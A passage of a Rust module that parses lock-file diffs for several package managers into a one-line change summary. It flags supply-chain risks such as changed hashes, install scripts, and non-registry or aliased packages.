//! What a lock file's change is, in one line ("react 18.2.0 → 18.3.1 · 3 others updated · 1 new package: left-pad"), and
//! by name what matters for security: a changed source, a hash changed or removed for the same version, an install script, a Git,
//! URL or folder package, a package that installs another. Ported from the reading part of the donor's
//! `lib/dependency-summary.ts`, for npm, pnpm, Yarn (classic and 2+), Cargo, Go (`go.sum`), uv and Poetry.
//!
//! It reads the patch alone. Every changed line must belong to a package the patch shows, or be one that needs none (a
//! dependency's range, a closing bracket, the format's version). Any other line, a package whose name or version is out
//! of view, or a hidden character: the file is not understood, and there is no summary.
//!
//! Dropped: `go.mod` (no lock file), line numbers, and folding by risk (a lock file is one bar whatever is in it).
//! Added: pnpm 9's `name@1.0.0: {}`, a package without dependencies.
//! A line removed from `go.sum` is not named: `go mod tidy` removes them routinely. Go checks a missing one against its
//! checksum database, except for private modules or with that database off (go.dev/ref/mod).
//! shortcut: a package is "new" when the patch shows no older entry of it, so a second copy of one the file has
//! elsewhere counts too; compare whole files if that misleads.

use std::collections::{BTreeSet, HashMap, HashSet};
use std::sync::LazyLock;

use regex::Regex;

use crate::diff::gaps::{RowKind, Side, parse_patch};
use crate::diff::safety::has_hidden_characters;

macro_rules! re {
    ($pattern:literal) => {{
        static RE: LazyLock<Regex> =
            LazyLock::new(|| Regex::new($pattern).expect("a valid pattern"));
        &*RE
    }};
}

/// A file a package manager writes, by its name: a diff shows it as one bar until asked.
pub fn is_lock_file(path: &str) -> bool {
    re!(r"(?:\.lock|\.lockb|-lock\.json|-lock\.yaml|\.lockfile|^go\.sum|^packages\.lock\.json)$")
        .is_match(path.rsplit('/').next().unwrap_or(path))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LockSummary {
    pub line: String,
    /// What to look at, gravest first: "Hash changed for the same version: react 18.2.0".
    pub risks: Vec<String>,
}

/// Larger patches are not read.
const MAX_PATCH: usize = 4_000_000;
/// Risks named; the rest are counted.
const NAMED: usize = 5;

/// A lock file's summary from its patch; none for a file the reader doesn't know or can't read whole.
pub fn lock_summary(path: &str, patch: &str) -> Option<LockSummary> {
    let name = path.rsplit('/').next().unwrap_or(path).to_lowercase();
    let read: fn(&[Row]) -> Option<Parsed> = match name.as_str() {
        "package-lock.json" => read_npm,
        "pnpm-lock.yaml" => read_pnpm,
        "yarn.lock" => read_yarn,
        "cargo.lock" => |rows| read_toml(rows, Toml::Cargo),
        "uv.lock" => |rows| read_toml(rows, Toml::Uv),
        "poetry.lock" => |rows| read_toml(rows, Toml::Poetry),
        "go.sum" => read_go_sum,
        _ => return None,
    };
    if patch.len() > MAX_PATCH {
        return None;
    }
    let mut rows: Vec<Row> = parse_patch(patch)
        .into_iter()
        .flat_map(|hunk| {
            hunk.rows.into_iter().enumerate().map(|(i, row)| Row {
                sides: match row.kind {
                    RowKind::Context => &[Side::Before, Side::After],
                    RowKind::Del => &[Side::Before],
                    RowKind::Add => &[Side::After],
                },
                changed: row.kind != RowKind::Context,
                text: row.text,
                first: i == 0,
                at: 0,
            })
        })
        .collect();
    for (at, row) in rows.iter_mut().enumerate() {
        row.at = at;
    }
    if !rows.iter().any(|r| r.changed)
        || rows
            .iter()
            .any(|r| r.changed && has_hidden_characters(&r.text))
    {
        return None;
    }
    summarize(read(&rows)?)
}

struct Row {
    sides: &'static [Side],
    changed: bool,
    text: String,
    /// A new hunk starts here: nothing carries over from the one before.
    first: bool,
    at: usize,
}

impl Row {
    fn indent(&self) -> usize {
        self.text.len() - self.text.trim_start_matches(' ').len()
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Origin {
    Registry,
    Git,
    Url,
    Path,
}

#[derive(Clone, Debug)]
struct Source {
    origin: Origin,
    text: String,
    /// Yarn 2+: the package its resolution names.
    resolves: Option<String>,
}

impl Source {
    fn new(origin: Origin, text: &str) -> Self {
        Self {
            origin,
            text: text.to_owned(),
            resolves: None,
        }
    }

    /// The host it names, or the source as written. A Cargo index in full: another one can be on the same host.
    fn place(&self) -> String {
        if let Some((_, index)) = self.text.split_once('+') {
            return index.to_owned();
        }
        host(&self.text).unwrap_or_else(|| self.text.clone())
    }

    /// A registry as one comparable text: a tarball's base, else the source as written, so another index on the same
    /// host is another registry.
    fn registry(&self) -> String {
        if self.resolves.is_some() {
            return "npm:".into();
        }
        let base = tarball(&self.text).map_or(self.text.clone(), |t| t.base);
        base.trim().trim_end_matches('/').to_owned()
    }

    /// The package a registry source installs under `name`, when it is another one.
    fn installs(&self, name: &str) -> Option<String> {
        if self.origin != Origin::Registry {
            return None;
        }
        if let Some(named) = &self.resolves {
            return (named != name).then(|| named.clone());
        }
        let t = tarball(&self.text)?;
        let short = name.rsplit('/').next().unwrap_or(name);
        if t.name != name {
            Some(t.name)
        } else if !t.file.starts_with(&format!("{short}-")) {
            Some(t.file)
        } else {
            None
        }
    }
}

/// The ecosystems' own registries, as `Source::registry` gives them.
const REGISTRIES: [&str; 6] = [
    "https://registry.npmjs.org",
    "https://registry.yarnpkg.com",
    "npm:",
    "registry+https://github.com/rust-lang/crates.io-index",
    "sparse+https://index.crates.io",
    "https://pypi.org/simple",
];
/// Hosts a Python package's files come from.
const FILE_HOSTS: [&str; 2] = ["pypi.org", "files.pythonhosted.org"];

fn host(url: &str) -> Option<String> {
    re!(r"(?i)^[a-z][a-z0-9+.-]*://(?:[^@/\s]+@)?([^/\s:?#]+)")
        .captures(url)
        .map(|c| c[1].to_lowercase())
}

struct Tarball {
    name: String,
    file: String,
    base: String,
}
/// A registry tarball's package and base: `https://r.example/@s/n/-/n-1.0.0.tgz`.
fn tarball(url: &str) -> Option<Tarball> {
    let clean = url.split(['#', '?']).next()?;
    let (package, file) = clean.split_once("/-/")?;
    let (mut base, name) = package.rsplit_once('/')?;
    let mut name = name.replace("%2f", "/").replace("%2F", "/");
    if let Some((rest, scope)) = base.rsplit_once('/')
        && scope.starts_with('@')
    {
        name = format!("{scope}/{name}");
        base = rest;
    }
    Some(Tarball {
        name,
        file: file.to_owned(),
        base: base.to_owned(),
    })
}

/// Where npm's and Yarn's `resolved` points.
fn npm_source(value: &str) -> Source {
    let text = value.trim();
    let origin =
        if re!(r"(?i)^(?:git\+|git:|github:|gitlab:|bitbucket:)|\.git(?:#|$)").is_match(text) {
            Origin::Git
        } else if re!(r"^(?:file:|link:|portal:|\.{0,2}/)").is_match(text) {
            Origin::Path
        } else if re!(r"(?i)^https?://.*/-/[^/]+\.tgz(?:[#?].*)?$").is_match(text) {
            Origin::Registry
        } else {
            Origin::Url
        };
    Source::new(origin, text.trim_start_matches("git+"))
}

/// Gravest first.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
enum RiskKind {
    Integrity,
    Source,
    Git,
    Url,
    Path,
    Alias,
    InstallScript,
}

/// A package on one side of the change, as far as the patch shows it.
#[derive(Debug)]
struct Entry {
    side: Side,
    /// The row it starts at: an unchanged one starts the same entry on both sides.
    at: usize,
    /// The project itself, not a package it uses.
    project: bool,
    name: Option<String>,
    version: Option<String>,
    header_changed: bool,
    /// Any of its lines changed.
    changed: bool,
    source: Option<(Source, bool)>,
    hash: Option<(String, bool)>,
    /// It runs a script when installed; whether that line changed.
    script: Option<bool>,
    /// Cargo: the patch shows it has no source, not only that it is out of view.
    sourceless: bool,
    /// What its dependency lists changed.
    dependencies: Vec<String>,
}

/// A package's file, by URL or name (uv, Poetry), or a Go module version.
struct Artifact {
    side: Side,
    key: String,
    hash: String,
    host: Option<String>,
    changed: bool,
    entry: Option<usize>,
}

impl Artifact {
    /// A URL's file name; Poetry's files and Go's modules are named as they are.
    fn file(&self) -> &str {
        match self.key.split_once("://") {
            Some((_, url)) => url.rsplit('/').next().unwrap_or(url),
            None => &self.key,
        }
    }
}

#[derive(Default)]
struct Risks(Vec<(RiskKind, String)>);

impl Risks {
    fn alias(&mut self, name: &str, target: &str) {
        self.0.push((
            RiskKind::Alias,
            format!("Another package: {name} installs {target}"),
        ));
    }

    /// A Git, URL or folder package; a registry is compared once every entry is read.
    fn outside(&mut self, source: &Source, what: &str) {
        self.0.push(match source.origin {
            Origin::Registry => return,
            Origin::Git => (RiskKind::Git, format!("Git package: {what}")),
            Origin::Path => (RiskKind::Path, format!("Folder or patched package: {what}")),
            Origin::Url => (
                RiskKind::Url,
                format!("URL package: {what} from {}", source.place()),
            ),
        });
    }
}

#[derive(Default)]
struct Parsed {
    entries: Vec<Entry>,
    artifacts: Vec<Artifact>,
    risks: Risks,
    /// What the project itself depends on, when the patch says so.
    direct: HashSet<String>,
}

impl Parsed {
    fn add(&mut self, side: Side, name: Option<String>, row: &Row) -> usize {
        self.entries.push(Entry {
            side,
            at: row.at,
            project: false,
            name,
            version: None,
            header_changed: row.changed,
            changed: row.changed,
            source: None,
            hash: None,
            script: None,
            sourceless: false,
            dependencies: Vec::new(),
        });
        self.entries.len() - 1
    }

    /// The project's own entry names what it depends on.
    fn with_direct(mut self) -> Self {
        for entry in self.entries.iter().filter(|e| e.project) {
            self.direct.extend(entry.dependencies.iter().cloned());
        }
        self
    }
}

fn unquote(text: &str) -> &str {
    let text = text.trim();
    let text = text.strip_suffix(',').unwrap_or(text).trim();
    ['"', '\'']
        .iter()
        .find_map(|&q| text.strip_prefix(q)?.strip_suffix(q))
        .unwrap_or(text)
}
fn closing(text: &str) -> bool {
    matches!(text.trim(), "}" | "]" | "}," | "],")
}

// ── npm: package-lock.json, versions 2 and 3 ────────────────────────────────

const NPM_LISTS: [&str; 7] = [
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
    "requires",
    "bundleDependencies",
    "bundledDependencies",
];
/// Objects inside an entry, whose keys are not entries, besides its lists.
const NPM_OBJECTS: [&str; 8] = [
    "engines",
    "funding",
    "bin",
    "peerDependenciesMeta",
    "workspaces",
    "cpu",
    "os",
    "libc",
];
const NPM_FIELDS: [&str; 14] = [
    "version",
    "resolved",
    "integrity",
    "link",
    "dev",
    "optional",
    "devOptional",
    "peer",
    "inBundle",
    "hasInstallScript",
    "hasShrinkwrap",
    "license",
    "name",
    "deprecated",
];
/// The file's own keys.
const NPM_TOP: [&str; 6] = [
    "name",
    "version",
    "lockfileVersion",
    "requires",
    "packages",
    "dependencies",
];

struct Frame {
    entry: usize,
    indent: usize,
    /// The list or object of the entry this side is inside, and its indent.
    nested: Option<(String, usize)>,
}

fn read_npm(rows: &[Row]) -> Option<Parsed> {
    let mut parsed = Parsed::default();
    let mut stacks: [Vec<Frame>; 2] = Default::default();
    // npm indents as package.json does, with tabs or any number of spaces: a package's key is two steps in.
    let blank = |r: &Row| r.text.len() - r.text.trim_start().len();
    let step = rows
        .iter()
        .find(|r| r.text.trim_start().starts_with("\"node_modules/"))
        .map(|r| blank(r) / 2)
        .or_else(|| rows.iter().any(|r| r.text.starts_with('\t')).then_some(1))
        .unwrap_or(2)
        .max(1);
    let object = |key: &str| NPM_OBJECTS.contains(&key) || NPM_LISTS.contains(&key);
    let field = |key: &str| NPM_FIELDS.contains(&key) || key == "extraneous" || object(key);
    for row in rows {
        if row.first {
            stacks = Default::default();
        }
        let (text, changed, indent) = (row.text.as_str(), row.changed, blank(row) / step * 2);
        if text.trim().is_empty() {
            if changed {
                return None;
            }
            continue;
        }
        let pair = re!(r#"^\s*"((?:[^"\\]|\\.)*)"\s*:\s*(.*?)\s*,?\s*$"#)
            .captures(text)
            .map(|c| (c[1].to_owned(), c[2].to_owned()));
        let closes = closing(text);
        for &side in row.sides {
            let stack = &mut stacks[side as usize];
            // Leave every entry this row is not inside.
            while stack
                .last()
                .is_some_and(|top| indent < top.indent || (indent == top.indent && !closes))
            {
                stack.pop();
            }
            if let Some(top) = stack.last_mut() {
                if closes && indent == top.indent {
                    parsed.entries[top.entry].changed |= changed;
                    stack.pop();
                    continue;
                }
                if let Some((_, at)) = &top.nested
                    && indent <= *at
                {
                    let ends = indent == *at && closes;
                    top.nested = None;
                    if ends {
                        parsed.entries[top.entry].changed |= changed;
                        continue;
                    }
                }
            }
            let in_object = stack
                .last()
                .and_then(|top| top.nested.as_ref())
                .is_some_and(|(key, _)| object(key) && key != "dependencies");
            // An object of an entry is never an entry, even with the entry out of view; inside an old file's
            // dependencies, objects are entries.
            if let Some((key, value)) = &pair
                && value == "{"
                && !in_object
                && (stack.last().is_some_and(|top| indent > top.indent + 2) || !object(key))
                && !(indent <= 2 && NPM_TOP.contains(&key.as_str()))
            {
                let package = key.rsplit_once("node_modules/").map(|(_, name)| name);
                let entry = parsed.add(side, Some(package.unwrap_or(key).to_owned()), row);
                parsed.entries[entry].project = package.is_none()
                    && (key.is_empty() || (key.contains('/') && !key.starts_with('@')));
                stack.push(Frame {
                    entry,
                    indent,
                    nested: None,
                });
                continue;
            }
            let Some(top) = stack.last_mut() else {
                // Outside any entry the patch shows: the file's own keys, a closing bracket, or a range in a
                // dependency list, which sits deeper than an entry's fields.
                let known = !changed
                    || closes
                    || text == "{"
                    || pair.as_ref().is_some_and(|(key, value)| {
                        (indent <= 2 && NPM_TOP.contains(&key.as_str()))
                            || (indent >= 8 && !field(key) && re!(r#"^"[^"]*"$"#).is_match(value))
                    })
                    || (indent >= 8 && re!(r#"^\s*"[^"]*",?\s*$"#).is_match(text));
                if known {
                    continue;
                }
                return None;
            };
            let at = top.entry;
            parsed.entries[at].changed |= changed;
            if let Some((list, _)) = &top.nested {
                if let Some((key, _)) = &pair
                    && changed
                    && NPM_LISTS.contains(&list.as_str())
                {
                    parsed.entries[at].dependencies.push(key.clone());
                }
                continue;
            }
            let Some((key, value)) = pair
                .as_ref()
                .filter(|(key, _)| indent == top.indent + 2 && field(key))
            else {
                if changed {
                    return None;
                }
                continue;
            };
            if value == "{" || value == "[" {
                top.nested = Some((key.clone(), indent));
                continue;
            }
            let value = unquote(value);
            let entry = &mut parsed.entries[at];
            match key.as_str() {
                "version" => entry.version = Some(value.to_owned()),
                "resolved" => entry.source = Some((npm_source(value), changed)),
                "link" if value == "true" => {
                    entry.source = Some((Source::new(Origin::Path, "link"), changed));
                }
                "integrity" => entry.hash = Some((value.to_owned(), changed)),
                "hasInstallScript" if value == "true" => entry.script = Some(changed),
                // An alias's real package.
                "name" if changed && !entry.project => {
                    let name = entry.name.clone().unwrap_or_default();
                    parsed.risks.alias(&name, value);
                }
                _ => {}
            }
        }
    }
    Some(parsed.with_direct())
}

// ── pnpm: pnpm-lock.yaml, versions 6 to 9 ───────────────────────────────────

const PNPM_FIELDS: [&str; 19] = [
    "resolution",
    "engines",
    "cpu",
    "os",
    "libc",
    "dependencies",
    "optionalDependencies",
    "peerDependencies",
    "peerDependenciesMeta",
    "transitivePeerDependencies",
    "dev",
    "optional",
    "requiresBuild",
    "hasBin",
    "deprecated",
    "bundledDependencies",
    "name",
    "version",
    "id",
];
const PNPM_TOP: [&str; 6] = [
    "importers",
    "packages",
    "snapshots",
    "dependencies",
    "devDependencies",
    "optionalDependencies",
];
const PNPM_DIRECT: [&str; 3] = ["dependencies", "devDependencies", "optionalDependencies"];

#[derive(Default)]
struct PnpmState {
    entry: Option<usize>,
    /// The file's section; none when the hunk doesn't show it.
    section: String,
    nested: String,
    /// The project's dependency whose lines these are.
    dependency: Option<String>,
}

/// pnpm's inline `{integrity: …, tarball: …}`.
fn pnpm_resolution(value: &str) -> (Option<String>, Option<Source>) {
    let fields: HashMap<&str, &str> = value
        .trim_matches(['{', '}'])
        .split(',')
        .filter_map(|part| part.split_once(':'))
        .map(|(key, value)| (key.trim(), unquote(value)))
        .collect();
    let kind = fields.get("type").copied();
    let source = if kind == Some("git") || fields.contains_key("repo") {
        Some(Source::new(
            Origin::Git,
            fields.get("repo").copied().unwrap_or(value),
        ))
    } else if kind == Some("directory") || fields.contains_key("directory") {
        Some(Source::new(Origin::Path, value))
    } else {
        fields.get("tarball").map(|url| {
            let folder = re!(r"^(?:file:|\.{0,2}/)").is_match(url);
            Source::new(if folder { Origin::Path } else { Origin::Url }, url)
        })
    };
    (fields.get("integrity").map(|h| (*h).to_owned()), source)
}

/// A changed version of the project's or a package's dependency that points outside the registry, or at another package.
fn pnpm_version(risks: &mut Risks, value: &str, name: &str) {
    let text = unquote(value);
    let origin = if re!(r"^(?:link:|file:|workspace:)").is_match(text) {
        Some(Origin::Path)
    } else if re!(r"^(?:git|github:|https?:)|://").is_match(text) {
        Some(if text.contains("git") {
            Origin::Git
        } else {
            Origin::Url
        })
    } else {
        None
    };
    if let Some(origin) = origin {
        risks.outside(&Source::new(origin, text), name);
    } else if let Some(target) = re!(r#"^(?:npm:)?(@?[^@\s'"(]+)@\S"#).captures(text)
        && &target[1] != name
    {
        risks.alias(name, &target[1]);
    }
}

fn read_pnpm(rows: &[Row]) -> Option<Parsed> {
    let mut parsed = Parsed::default();
    let mut states: [PnpmState; 2] = Default::default();
    for row in rows {
        if row.first {
            states = Default::default();
        }
        let (text, changed, indent) = (row.text.as_str(), row.changed, row.indent());
        if text.trim().is_empty() {
            for &side in row.sides {
                states[side as usize].entry = None;
            }
            continue;
        }
        let pair = re!(r#"^\s*['"]?([^'":]+?)['"]?:(?:\s+(.*?))?\s*$"#)
            .captures(text)
            .map(|c| {
                let value = c.get(2).map_or("", |m| m.as_str());
                (c[1].to_owned(), value.to_owned())
            });
        // `/name@1.0.0:`, `name@1.0.0:`, `'@scope/name@1.0.0(peer@2.0.0)':`, and `name@1.0.0: {}`.
        let package = re!(
            r#"^ {2}['"]?/?((?:@[^@/\s'"]+/)?[^@/\s'"(]+)@([^(\s'":]+)(?:\([^'"]*\))?['"]?:\s*(?:\{\}\s*)?$"#
        )
        .captures(text);
        for &side in row.sides {
            let st = &mut states[side as usize];
            if indent == 0 {
                let key = pair.as_ref().map_or("", |(key, _)| key);
                *st = PnpmState {
                    section: key.to_owned(),
                    ..PnpmState::default()
                };
                let value = pair.as_ref().is_some_and(|(_, value)| !value.is_empty());
                if changed && key != "lockfileVersion" && (value || !PNPM_TOP.contains(&key)) {
                    return None;
                }
                continue;
            }
            let direct = PNPM_DIRECT.contains(&st.section.as_str());
            if indent == 2 {
                st.nested.clear();
                st.dependency = None;
                st.entry = None;
                if let Some(c) = package
                    .as_ref()
                    .filter(|_| st.section != "importers" && !direct)
                {
                    let entry = parsed.add(side, Some(c[1].to_owned()), row);
                    parsed.entries[entry].version = Some(c[2].to_owned());
                    st.entry = Some(entry);
                    continue;
                }
                match &pair {
                    // The one project's own dependency (pnpm 6), or an importer's path.
                    Some((key, value)) if value.is_empty() => {
                        if direct {
                            st.dependency = Some(key.clone());
                            if changed {
                                parsed.direct.insert(key.clone());
                            }
                        }
                    }
                    _ if changed => return None,
                    _ => {}
                }
                continue;
            }
            if let Some(at) = st.entry {
                parsed.entries[at].changed |= changed;
                if indent > 4 {
                    // A dependency list's `name: version`, or a line of engines, cpu and the like.
                    if let Some((key, value)) = &pair
                        && changed
                        && st.nested.ends_with("ependencies")
                    {
                        pnpm_version(&mut parsed.risks, value, key);
                    }
                    continue;
                }
                let Some((key, value)) = pair
                    .as_ref()
                    .filter(|(key, _)| PNPM_FIELDS.contains(&key.as_str()))
                else {
                    if changed {
                        return None;
                    }
                    continue;
                };
                st.nested = if value.is_empty() {
                    key.clone()
                } else {
                    String::new()
                };
                let entry = &mut parsed.entries[at];
                match key.as_str() {
                    "resolution" => {
                        let (hash, source) = pnpm_resolution(value);
                        entry.hash = hash.map(|h| (h, changed));
                        entry.source = source.map(|s| (s, changed));
                    }
                    "requiresBuild" if value == "true" => entry.script = Some(changed),
                    "version" if !value.is_empty() => {
                        entry.version = Some(unquote(value).to_owned());
                    }
                    "name" if changed => {
                        let name = entry.name.clone().unwrap_or_default();
                        parsed.risks.alias(&name, unquote(value));
                    }
                    _ => {}
                }
                continue;
            }
            // No package the patch shows: a project's dependency, or a package's dependency list.
            match &pair {
                Some((key, value)) if indent == 6 && value.is_empty() => {
                    st.dependency = Some(key.clone());
                    if changed {
                        parsed.direct.insert(key.clone());
                    }
                }
                _ if !changed => {}
                Some((key, value))
                    if (indent == 8 || (indent == 4 && direct))
                        && matches!(key.as_str(), "specifier" | "version") =>
                {
                    let name = st.dependency.clone();
                    parsed.direct.extend(name.clone());
                    pnpm_version(
                        &mut parsed.risks,
                        value,
                        name.as_deref().unwrap_or("a dependency"),
                    );
                }
                Some((key, value))
                    if indent == 4 && value.is_empty() && PNPM_DIRECT.contains(&key.as_str()) => {}
                Some((key, value)) if indent == 6 && !value.starts_with(['{', '[']) => {
                    pnpm_version(&mut parsed.risks, value, key);
                }
                _ if indent == 6 && re!(r"^\s*- [^\s:]+$").is_match(text) => {}
                _ => return None,
            }
        }
    }
    Some(parsed)
}

// ── Yarn: yarn.lock, classic and 2+ ─────────────────────────────────────────

const YARN_FIELDS: [&str; 6] = [
    "version",
    "resolved",
    "integrity",
    "dependencies",
    "optionalDependencies",
    "uid",
];
const BERRY_FIELDS: [&str; 12] = [
    "version",
    "resolution",
    "dependencies",
    "peerDependencies",
    "dependenciesMeta",
    "peerDependenciesMeta",
    "bin",
    "checksum",
    "languageName",
    "linkType",
    "conditions",
    "cacheKey",
];

/// `lodash@npm:4.17.21` as its name and the rest; a scope's `@` is part of the name.
fn at_version(spec: &str) -> Option<(&str, &str)> {
    let at = spec.char_indices().skip(1).find(|(_, c)| *c == '@')?.0;
    Some((&spec[..at], &spec[at + 1..]))
}

/// A changed range in a dependency list that points outside the registry, or at another package.
fn yarn_range(risks: &mut Risks, name: &str, spec: &str) {
    if let Some(alias) = re!(r"^npm:(@?[^@\s]+)@").captures(spec)
        && &alias[1] != name
    {
        risks.alias(name, &alias[1]);
    } else if spec.starts_with("patch:") {
        risks.outside(&Source::new(Origin::Path, spec), name);
    } else if !re!(r"^(?:[\^~<>=*\dxX|\s.-]|npm:|workspace:|[A-Za-z]+$)").is_match(spec) {
        risks.outside(&npm_source(spec), name);
    }
}

fn read_yarn(rows: &[Row]) -> Option<Parsed> {
    let berry = rows.iter().any(|r| {
        re!(r"^(?: {2}(?:version|resolution|checksum|languageName|linkType)|__metadata):")
            .is_match(&r.text)
    });
    let classic = rows
        .iter()
        .any(|r| re!(r#"^ {2}(?:version|resolved|integrity) "?"#).is_match(&r.text));
    if berry && classic {
        return None;
    }
    let fields: &[&str] = if berry { &BERRY_FIELDS } else { &YARN_FIELDS };
    let mut parsed = Parsed::default();
    // The entry each side is in, and the list inside it.
    let mut states: [(Option<usize>, String); 2] = Default::default();
    for row in rows {
        if row.first {
            states = Default::default();
        }
        let (text, changed, indent) = (row.text.as_str(), row.changed, row.indent());
        if text.starts_with('#') {
            continue;
        }
        let dependency = re!(r#"^\s+("[^"]+"|[^\s:"]+):? +(\S.*?)\s*$"#)
            .captures(text)
            .map(|c| {
                (
                    unquote(c.get(1).unwrap().as_str()),
                    unquote(c.get(2).unwrap().as_str()),
                )
            });
        for &side in row.sides {
            let (entry, nested) = &mut states[side as usize];
            if text.trim().is_empty() {
                (*entry, *nested) = Default::default();
                continue;
            }
            if indent == 0 {
                let header = text.strip_suffix(':');
                let name = header
                    .and_then(|h| at_version(unquote(h.split(',').next()?.trim_matches('"'))))
                    .map(|(name, _)| name.to_owned());
                let project = text == "__metadata:" || text.contains("@workspace:");
                if changed && name.is_none() && !project {
                    return None;
                }
                nested.clear();
                *entry = header.map(|_| parsed.add(side, name, row));
                if let Some(at) = *entry {
                    parsed.entries[at].project = project;
                }
                continue;
            }
            let Some(at) = *entry else {
                // A range of an entry the patch doesn't show.
                if changed {
                    let (name, range) = dependency.filter(|_| indent >= 4)?;
                    yarn_range(&mut parsed.risks, name, range);
                }
                continue;
            };
            parsed.entries[at].changed |= changed;
            if indent > 2 {
                if changed && nested.is_empty() {
                    return None;
                }
                if let Some((name, range)) = dependency
                    && changed
                    && nested.ends_with("ependencies")
                {
                    parsed.entries[at].dependencies.push(name.to_owned());
                    yarn_range(&mut parsed.risks, name, range);
                }
                continue;
            }
            let found = if berry {
                re!(r"^ {2}(\w+):\s*(.*)$").captures(text)
            } else {
                re!(r"^ {2}(\w+)(?::\s*$| +(.*)$)").captures(text)
            };
            let Some(found) = found.filter(|c| fields.contains(&&c[1])) else {
                if changed {
                    return None;
                }
                continue;
            };
            let value = unquote(found.get(2).map_or("", |m| m.as_str()));
            *nested = if value.is_empty() {
                found[1].to_owned()
            } else {
                String::new()
            };
            let entry = &mut parsed.entries[at];
            match &found[1] {
                "version" => entry.version = Some(value.to_owned()),
                "resolved" => entry.source = Some((npm_source(value), changed)),
                "integrity" | "checksum" => entry.hash = Some((value.to_owned(), changed)),
                "resolution" => {
                    let (name, spec) = at_version(value).unwrap_or(("", value));
                    let source = if spec.starts_with("npm:") {
                        Source {
                            resolves: Some(name.to_owned()),
                            ..Source::new(Origin::Registry, spec)
                        }
                    } else if spec.starts_with("workspace:") {
                        Source::new(Origin::Registry, spec)
                    } else if spec.starts_with("patch:") {
                        Source::new(Origin::Path, spec)
                    } else {
                        npm_source(spec)
                    };
                    entry.source = Some((source, changed));
                }
                _ => {}
            }
        }
    }
    Some(parsed.with_direct())
}

// ── TOML: Cargo.lock, uv.lock, poetry.lock ──────────────────────────────────

#[derive(Clone, Copy, PartialEq, Eq)]
enum Toml {
    Cargo,
    Uv,
    Poetry,
}

impl Toml {
    fn fields(self) -> &'static [&'static str] {
        match self {
            Self::Cargo => &[
                "name",
                "version",
                "source",
                "checksum",
                "dependencies",
                "replace",
            ],
            Self::Uv => &[
                "name",
                "version",
                "source",
                "dependencies",
                "optional-dependencies",
                "dev-dependencies",
                "sdist",
                "wheels",
                "resolution-markers",
                "marker",
                "metadata",
            ],
            Self::Poetry => &[
                "name",
                "version",
                "description",
                "optional",
                "python-versions",
                "files",
                "groups",
                "markers",
                "develop",
                "category",
                "extras",
            ],
        }
    }

    /// The file's own tables.
    fn tables(self) -> &'static [&'static str] {
        match self {
            Self::Cargo => &[],
            Self::Uv => &["options", "manifest"],
            Self::Poetry => &["metadata", "metadata.files"],
        }
    }

    fn source(self, value: &str) -> Option<Source> {
        if self == Self::Cargo {
            let value = unquote(value);
            let (kind, _) = value.split_once('+').unwrap_or((value, ""));
            return Some(match kind {
                "registry" | "sparse" => Source::new(Origin::Registry, value),
                "git" => Source::new(Origin::Git, &value[4..]),
                "path" => Source::new(Origin::Path, value),
                _ => Source::new(Origin::Url, value),
            });
        }
        // uv's `{ registry = "…" }`.
        let c = re!(r#"\{\s*(\w+)\s*=\s*"([^"]*)""#).captures(value)?;
        Some(Source::new(
            match &c[1] {
                "registry" => Origin::Registry,
                "git" => Origin::Git,
                "url" => Origin::Url,
                _ => Origin::Path,
            },
            &c[2],
        ))
    }
}

/// The file's own keys, outside any package.
const TOML_TOP: [&str; 7] = [
    "revision",
    "requires-python",
    "resolution-markers",
    "supported-markers",
    "lock-version",
    "python-versions",
    "content-hash",
];

#[derive(Default)]
struct TomlState {
    entry: Option<usize>,
    table: String,
    /// The list these lines are items of.
    list: String,
}

fn read_toml(rows: &[Row], format: Toml) -> Option<Parsed> {
    let mut parsed = Parsed::default();
    let mut states: [TomlState; 2] = Default::default();
    for row in rows {
        if row.first {
            states = Default::default();
        }
        let (text, changed) = (row.text.as_str(), row.changed);
        if text.trim_start().starts_with('#') {
            continue;
        }
        let quoted = |pattern: &Regex| pattern.captures(text).map(|c| c[1].to_owned());
        let pair = re!(r#"^\s*([\w.-]+|"[^"]+")\s*=\s*(.*?)\s*$"#)
            .captures(text)
            .map(|c| (c[1].to_owned(), c[2].to_owned()));
        let opens = pair.as_ref().filter(|(_, v)| {
            v.starts_with('[') && !v.trim_end_matches(',').trim_end().ends_with(']')
        });
        for &side in row.sides {
            let st = &mut states[side as usize];
            // Cargo writes a crate's source right after its version.
            if let Some(at) = st.entry.filter(|_| format == Toml::Cargo) {
                let entry = &mut parsed.entries[at];
                entry.sourceless |= entry.version.is_some()
                    && entry.source.is_none()
                    && !text.starts_with("source");
            }
            if text.trim().is_empty() {
                st.list.clear();
                continue;
            }
            // A package's file: `{ url = "…", hash = "sha256:…" }`, or Poetry's `{file = "…", hash = "…"}`.
            let url = quoted(re!(r#"\burl\s*=\s*"([^"]+)""#));
            if format != Toml::Cargo
                && let Some(hash) = quoted(re!(r#"\bhash\s*=\s*"([^"]+)""#))
                && let Some(key) = url
                    .clone()
                    .or_else(|| quoted(re!(r#"\bfile\s*=\s*"([^"]+)""#)))
            {
                if let Some(at) = st.entry {
                    parsed.entries[at].changed |= changed;
                }
                parsed.artifacts.push(Artifact {
                    side,
                    key,
                    hash,
                    host: url.as_deref().and_then(host),
                    changed,
                    entry: st.entry,
                });
                continue;
            }
            if let Some(table) = quoted(re!(r"^\[\[?([^\]]+)\]\]?\s*$")) {
                st.list.clear();
                if table == "package" {
                    st.entry = Some(parsed.add(side, None, row));
                } else if let Some(at) = st.entry.filter(|_| table.starts_with("package.")) {
                    parsed.entries[at].changed |= changed;
                } else {
                    st.entry = None;
                    if changed && !format.tables().contains(&table.as_str()) {
                        return None;
                    }
                }
                st.table = table;
                continue;
            }
            // `name` is a package's first key: with its table's header out of view, it starts the entry.
            if st.entry.is_none()
                && st.table.is_empty()
                && re!(r#"^name\s*=\s*"[^"]+"\s*$"#).is_match(text)
            {
                st.entry = Some(parsed.add(side, None, row));
                st.table = "package".into();
            }
            let Some(at) = st.entry else {
                // The file's own keys and tables, and an item of a dependency list or its end. The format's version is
                // a number; a package's is text, and needs its entry.
                let known = !changed
                    || pair.as_ref().is_some_and(|(key, value)| {
                        st.table.is_empty()
                            && (TOML_TOP.contains(&key.as_str())
                                || (key == "version" && value.parse::<u32>().is_ok()))
                    })
                    || format.tables().contains(&st.table.as_str())
                    || closing(text)
                    || re!(r#"^\s+(?:"[^"]+"|\{[^}]*\}),?\s*$"#).is_match(text);
                if known {
                    continue;
                }
                return None;
            };
